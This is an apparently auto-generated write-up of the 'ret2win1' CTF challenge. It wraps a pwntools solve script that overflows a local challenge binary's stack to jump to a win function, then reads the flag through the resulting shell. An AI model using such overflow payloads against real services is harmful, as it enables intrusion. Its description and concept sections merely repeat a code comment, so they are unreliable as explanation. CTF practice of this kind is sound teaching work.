# ret2win1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-523E4FD44406AD01`
> Repository: securinets-insat/Friendly-CTF-2024
> Original path: Pwn/ret2win1/solve.py
> Source: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Pwn/ret2win1/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Friendly CTF 2024
**Difficulty:** 

## Description

p=remote("localhost",10001) i got my shell now i get the flag

## Concept

p=remote("localhost",10001) i got my shell now i get the flag

## Objective

Use the documented ret2win1 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- ret2win1
- binary_exploitation

## Tools

pwntools, gdb

## Phases

### analysis: Review the documented script

p=remote("localhost",10001) i got my shell now i get the flag

**Expected:** The script's inputs and assumptions match the target.

### exploitation: ret2win1

Run the documented ret2win1 script with challenge-specific values.

```python
from pwn import *

p=process("./main")
#p=remote("localhost",10001)

gdb.attach(p)
p.sendline(b"a"*0x18+p64(0x00000000004013fd))

# i got my shell now i get the flag
p.sendline("cat flag.txt")

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `securinets-insat/Friendly-CTF-2024`
- Path: `Pwn/ret2win1/solve.py`
- Commit: `6535e0782a956af7a1f84f227d1c63189bc73a52`
- URL: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Pwn/ret2win1/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
